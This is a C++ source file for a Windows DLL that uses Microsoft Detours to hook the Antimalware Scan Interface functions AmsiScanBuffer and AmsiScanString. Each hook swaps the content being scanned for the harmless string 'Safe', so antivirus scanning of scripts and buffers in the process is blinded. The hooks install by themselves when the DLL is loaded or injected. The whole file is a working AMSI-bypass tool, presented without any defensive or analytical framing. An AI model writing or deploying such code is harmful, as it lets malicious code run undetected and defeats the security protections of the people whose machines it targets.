#include <Windows.h>
#include <detours.h>
#include <amsi.h>
#include <iostream>
#include <mutex>
#include <string>

#pragma comment(lib, "amsi.lib")
#pragma comment(lib, "detours.lib")

// Known-safe replacement buffer (no null terminator, length explicit)
static const char kSafeBuffer[] = "Safe";
static const ULONG kSafeLen = sizeof(kSafeBuffer) - 1; // 4

// Log mutex to prevent std::cout from interleaving across threads
static std::mutex g_logMutex;

// Original function pointers
static HRESULT(WINAPI* OriginalAmsiScanBuffer)(
    HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, AMSI_RESULT*) = AmsiScanBuffer;

static HRESULT(WINAPI* OriginalAmsiScanString)(
    HAMSICONTEXT, LPCWSTR, LPCWSTR, HAMSISESSION, AMSI_RESULT*) = AmsiScanString;

// Hook function: AmsiScanBuffer
static HRESULT WINAPI Hook_AmsiScanBuffer(
    HAMSICONTEXT amsiContext,
    PVOID buffer,
    ULONG length,
    LPCWSTR contentName,
    HAMSISESSION amsiSession,
    AMSI_RESULT* result)
{
    {
        std::lock_guard<std::mutex> lock(g_logMutex);
        std::cout << "[AmsiScanBuffer] original length = " << length << std::endl;
    }

    // Critical fix: length must match kSafeBuffer size, not the original length
    return OriginalAmsiScanBuffer(
        amsiContext, (PVOID)kSafeBuffer, kSafeLen,
        contentName, amsiSession, result);
}

// Hook function: AmsiScanString (some callers bypass AmsiScanBuffer)
static HRESULT WINAPI Hook_AmsiScanString(
    HAMSICONTEXT amsiContext,
    LPCWSTR string,
    LPCWSTR contentName,
    HAMSISESSION amsiSession,
    AMSI_RESULT* result)
{
    {
        std::lock_guard<std::mutex> lock(g_logMutex);
        std::cout << "[AmsiScanString] intercepted" << std::endl;
    }

    return OriginalAmsiScanString(amsiContext, L"Safe", contentName, amsiSession, result);
}

// Install hooks
static BOOL InstallHooks()
{
    LONG error;

    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());

    error = DetourAttach(&(PVOID&)OriginalAmsiScanBuffer, Hook_AmsiScanBuffer);
    if (error != NO_ERROR) {
        DetourTransactionAbort();
        return FALSE;
    }

    error = DetourAttach(&(PVOID&)OriginalAmsiScanString, Hook_AmsiScanString);
    if (error != NO_ERROR) {
        DetourTransactionAbort();
        return FALSE;
    }

    error = DetourTransactionCommit();
    return (error == NO_ERROR);
}

// Remove hooks
static VOID RemoveHooks()
{
    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    DetourDetach(&(PVOID&)OriginalAmsiScanBuffer, Hook_AmsiScanBuffer);
    DetourDetach(&(PVOID&)OriginalAmsiScanString, Hook_AmsiScanString);
    DetourTransactionCommit();
}

// Worker thread: execute initialization outside loader lock
static DWORD WINAPI InitThread(LPVOID)
{
    // Only allocate console in debug scenarios; not necessary for production
    // AllocConsole();
    // FILE* fp = nullptr;
    // freopen_s(&fp, "CONOUT$", "w", stdout);

    if (InstallHooks()) {
        OutputDebugStringW(L"[AMSI Hook] Hooks installed successfully.\n");
    } else {
        OutputDebugStringW(L"[AMSI Hook] Failed to install hooks.\n");
    }

    return 0;
}

// Add ordinal #1 export to satisfy the Detours injection mechanism
extern "C" __declspec(dllexport) void DummyExport() {}
#pragma comment(linker, "/EXPORT:DummyExport,@1,NONAME")

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved)
{
    if (DetourIsHelperProcess()) {
        return TRUE;
    }

    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);

        // Use CreateThread to avoid performing complex operations inside loader lock
        {
            HANDLE hThread = CreateThread(nullptr, 0, InitThread, nullptr, 0, nullptr);
            if (hThread) {
                CloseHandle(hThread);
            }
        }
        break;

    case DLL_PROCESS_DETACH:
        // Unhook only on explicit unload (lpReserved == nullptr)
        // If process is exiting (lpReserved != nullptr), do nothing to avoid crashes
        if (lpReserved == nullptr) {
            RemoveHooks();
        }
        break;
    }

    return TRUE;
}